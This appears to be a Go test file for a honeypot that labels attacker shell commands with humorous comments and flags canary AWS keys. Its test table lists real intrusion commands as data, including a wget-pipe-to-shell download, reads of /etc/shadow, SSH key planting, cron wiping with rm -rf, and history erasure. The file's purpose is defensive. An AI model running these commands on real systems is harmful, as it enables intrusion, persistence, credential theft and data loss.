package main

import (
	"regexp"
	"slices"
	"strings"
	"testing"
)

func quipBrain(t *testing.T) *brain {
	return newBrain(config{DataDir: t.TempDir(), IceComments: true})
}

// ruleOf names the rule a comment comes from.
func ruleOf(ice string) string {
	for _, q := range quips {
		for _, s := range q.Say {
			if s == ice || strings.Contains(s, "%s") && regexp.MustCompile("^"+strings.Replace(regexp.QuoteMeta(s), "%s", `\d+`, 1)+"$").MatchString(ice) {
				return q.ID
			}
		}
	}
	return ""
}

// The commands are the ones bots really send.
func TestQuipFitsTheCommand(t *testing.T) {
	b := quipBrain(t)
	b.cfg.CanaryKey = "AKIAIOSFODNN7EXAMPLE"
	for _, c := range []struct{ cmd, out, want string }{
		{"nproc", "64\n", "corecount"},
		{"nproc", "sh: nproc: not found", "cpu"},
		{"cat /proc/cpuinfo | grep name | wc -l", "64", "corecount"},
		{`nvidia-smi -q | grep "Product Name" | head -n 1 | awk '{print $4}'`, "NVIDIA A100-PCIE-40GB", "gpus"},
		{`nvidia-smi -q | grep "Product Name" | awk '{print $4}' | grep . -c`, "2", "gpus"},
		{"lspci | grep VGA -c", "0", "gpulook"},
		{"/bin/./uname -s -v -n -r -m", "Linux", "os"},
		{"uptime -p", "up 1 day", "uptime"},
		{"cd ~; chattr -ia .ssh; lockr -ia .ssh", "", "sshkey"},
		{`uname -a && nproc && sh -c 'mkdir -p .ssh && echo "ssh-rsa AAAAB3" >> authorized_keys'`, "", "sshkey"},
		{"uname -a;id;cat /etc/shadow /etc/passwd;echo Password123 |passwd daemon --stdin", "", "password"},
		{"cat /etc/passwd 2>/dev/null | wc -l", "31", "userlist"},
		{"curl ipinfo.io/org", "", "whereami"},
		{"cd /tmp; wget http://203.0.113.9/x.sh -O- | sh", "", "download"},
		{"scp -t /var/tmp", "", "upload"},
		{"for d in /usr/share/cowrie /opt/kippo; do [ -d $d ] && echo $d; done", "", "honeypot"},
		{"unset HISTFILE;unset HISTSAVE", "", "tracks"},
		{"cat ~/.bash_history | wc -l", "12", "diary"},
		{"crontab -l", "", "cronlook"},
		{"crontab -r ; rm -rf /var/tmp/*", "", "cronwipe"},
		{"echo root > /tmp/d.log", "", "write"},
		{"ps -ef | grep '[Mm]iner'", "", "minerlook"},
		{"locate D877F783D5D3EF8Cs", "", "messages"},
		{"/bin/busybox SORA", "SORA: applet not found", "busybox"},
		{"enable", "", "router"},
		{"echo SHELL_TEST", "SHELL_TEST", "echo"},
		{"cat /srv/app/.env", "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE", "canary"},
		{"cat /srv/app/.env", "AWS_ACCESS_KEY_ID=AKIAOTHEROTHER000000", "secrets"},
		{"whoami", "root", "root"},
		{"whoami", "deploy", ""},
		{"zpz}ld", "command not found", ""},
		{"", "", ""},
	} {
		for range 12 { // the phrase is picked at random
			if got := ruleOf(b.quip(c.cmd, c.out, nil)); got != c.want {
				t.Errorf("%q: %q, want %q", c.cmd, got, c.want)
				break
			}
		}
	}
	b.cfg.CanaryKey = "" // no canary set: nothing may be called one
	if got := ruleOf(b.quip("cat .env", "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE", nil)); got != "secrets" {
		t.Errorf("without a canary: %q", got)
	}
}

func TestQuipPhrases(t *testing.T) {
	seen := map[string]bool{}
	for _, q := range quips {
		if len(q.Say) < 2 {
			t.Errorf("%s: a single phrase gets old", q.ID)
		}
		for _, s := range q.Say {
			if seen[s] || len(s) > 72 || strings.ToLower(s[:1]) != s[:1] && !strings.HasPrefix(s, "Linux") || !strings.HasSuffix(s, ".") && !strings.HasSuffix(s, "?") {
				t.Errorf("%s: %q", q.ID, s)
			}
			seen[s] = true
		}
	}
	if len(seen) < 80 {
		t.Errorf("only %d phrases", len(seen))
	}
}

func TestQuipNeverTwiceInAVisit(t *testing.T) {
	b := quipBrain(t)
	var cmds []Cmd
	n := map[string]int{}
	for range 30 {
		c := Cmd{Cmd: "uptime", Out: "up", Ice: b.quip("uptime", "up", cmds)}
		cmds = append(cmds, c)
		if c.Ice != "" {
			n[c.Ice]++
		}
	}
	if len(n) < 2 {
		t.Errorf("only %v", n)
	}
	for s, k := range n {
		if k > 1 {
			t.Errorf("%q said %d times", s, k)
		}
	}
}

// Through the log the real shell writes: a session, a one-off command, the replay.
func TestQuipReachesTheViews(t *testing.T) {
	b := quipBrain(t)
	long := "cd ~; " + strings.Repeat("true; ", 60) + "crontab -l"
	for _, l := range []string{
		`{"event":{"Protocol":"SSH","SourceIp":"3.4.5.6","Status":"Start","ID":"s1","User":"root"}}`,
		`{"event":{"Protocol":"SSH","SourceIp":"3.4.5.6","Status":"Interaction","ID":"s1","Command":"uptime","CommandOutput":"up"}}`,
		`{"event":{"Protocol":"SSH","SourceIp":"3.4.5.6","Status":"Interaction","ID":"s1","Command":"` + long + `","CommandOutput":""}}`,
	} {
		b.onShell(l)
	}
	b.mu.Lock()
	defer b.mu.Unlock()
	live, pub := b.liveView(), b.publicLiveView()
	if len(live) != 1 || ruleOf(live[0].Cmds[0].Ice) != "uptime" || ruleOf(live[0].Cmds[1].Ice) != "cronlook" {
		t.Fatalf("live: %+v", live)
	}
	if pub[0].Cmds[0].Ice != live[0].Cmds[0].Ice {
		t.Errorf("public: %+v", pub[0].Cmds)
	}
	if tr := b.transcript("3.4.5.6"); len(tr) != 2 || tr[0].Ice != live[0].Cmds[0].Ice {
		t.Errorf("dossier: %+v", tr)
	}
}

// The public page must not tell a thief that the key is an alarm.
func TestCanaryQuipStaysPrivate(t *testing.T) {
	b := quipBrain(t)
	b.cfg.CanaryKey = "AKIAIOSFODNN7EXAMPLE"
	c := Cmd{Cmd: "cat .env", Out: b.cfg.CanaryKey}
	c.Ice = b.quip(c.Cmd, c.Out, nil)
	if ruleOf(c.Ice) != "canary" {
		t.Fatal(c.Ice)
	}
	if p := publicCmds([]Cmd{c}); p[0].Ice != "" {
		t.Errorf("public: %q", p[0].Ice)
	}
}

func TestQuipSwitch(t *testing.T) {
	b := quipBrain(t)
	b.S.Replay = []Cmd{{Cmd: "uptime"}, {Cmd: "zalee"}}
	b.S.Bosses = []BossFight{{Cmds: []Cmd{{Cmd: "crontab -l"}}}}
	has := func() bool {
		return slices.ContainsFunc(append(slices.Clone(b.S.Replay), b.S.Bosses[0].Cmds...), func(c Cmd) bool { return c.Ice != "" })
	}
	b.quipStored() // recorded before there were comments
	if b.S.Replay[0].Ice == "" || b.S.Bosses[0].Cmds[0].Ice == "" {
		t.Errorf("%+v %+v", b.S.Replay, b.S.Bosses)
	}
	was := b.S.Replay[0].Ice
	if b.quipStored(); b.S.Replay[0].Ice != was {
		t.Error("a restart changed the comment")
	}
	b.cfg.IceComments = false
	if b.quipStored(); has() || b.quip("uptime", "", nil) != "" {
		t.Error("still talking when turned off")
	}
}

// The demo page has no brain behind it: its comments must be ones the brain would make.
func TestDemoQuips(t *testing.T) {
	m := regexp.MustCompile(`\{cmd:'([^']*)',ice:"([^"]*)"`).FindAllSubmatch(indexHTML, -1)
	if len(m) < 5 {
		t.Fatalf("%d comments in the demo", len(m))
	}
	b := quipBrain(t)
	for _, x := range m {
		if got, want := ruleOf(string(x[2])), ruleOf(b.quip(string(x[1]), "", nil)); got == "" || got != want {
			t.Errorf("%s: %q is from %q, not %q", x[1], x[2], got, want)
		}
	}
}
